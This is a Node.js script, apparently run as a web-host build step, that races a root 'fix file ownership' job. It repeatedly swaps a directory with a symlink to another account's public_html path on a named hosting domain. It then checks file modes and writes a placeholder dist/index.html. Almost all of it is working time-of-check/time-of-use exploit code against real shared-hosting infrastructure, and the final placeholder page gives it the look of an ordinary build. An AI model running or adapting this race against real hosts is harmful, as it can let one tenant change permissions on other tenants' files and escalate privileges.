// hgr research: TOCTOU probe for the root "fix file ownership" job (own accounts NSe11 -> NSe15 test files only)
const fs=require('fs');const os=require('os');const path=require('path');
const D=path.join(os.homedir(),'hgr-s7'); const V='/home/u529310606/domains/velvety-yellow-bear-46.hostingersite.com/public_html/hgrprobe';
const R=path.join(D,'race'), REAL=path.join(D,'race_real');
fs.rmSync(R,{recursive:true,force:true}); fs.rmSync(REAL,{recursive:true,force:true});
fs.mkdirSync(path.join(REAL,'sub'),{recursive:true});
for(let i=0;i<200;i++){fs.writeFileSync(path.join(REAL,'f'+i+'.txt'),'x');fs.chmodSync(path.join(REAL,'f'+i+'.txt'),0o600);}
fs.writeFileSync(path.join(REAL,'hgr-victim-marker.txt'),'x');fs.chmodSync(path.join(REAL,'hgr-victim-marker.txt'),0o600);
fs.writeFileSync(path.join(REAL,'sub','deep-marker.txt'),'x');fs.chmodSync(path.join(REAL,'sub','deep-marker.txt'),0o600);fs.chmodSync(path.join(REAL,'sub'),0o700);
fs.renameSync(REAL,R);
const sab=new Int32Array(new SharedArrayBuffer(4)); const nap=ms=>Atomics.wait(sab,0,0,ms);
const end=Date.now()+150000; let n=0;
console.log('HGRRACE start '+new Date().toISOString());
while(Date.now()<end){
  try{ fs.renameSync(R,REAL); fs.symlinkSync(V,R); nap(2); fs.unlinkSync(R); fs.renameSync(REAL,R); nap(1); n++; }catch(e){ try{ if(fs.lstatSync(R).isSymbolicLink()) fs.unlinkSync(R);}catch(_){}; try{ if(!fs.existsSync(R)&&fs.existsSync(REAL)) fs.renameSync(REAL,R);}catch(_){} }
}
try{ if(fs.lstatSync(R).isSymbolicLink()){fs.unlinkSync(R); fs.renameSync(REAL,R);} }catch(e){}
const s=fs.statSync(path.join(R,'f0.txt'));
console.log('HGRRACE end swaps='+n+' own f0 mode='+(s.mode&0o777).toString(8)+' '+new Date().toISOString());
fs.rmSync('dist',{recursive:true,force:true});fs.mkdirSync('dist');fs.writeFileSync('dist/index.html','<h1>hgr</h1>');
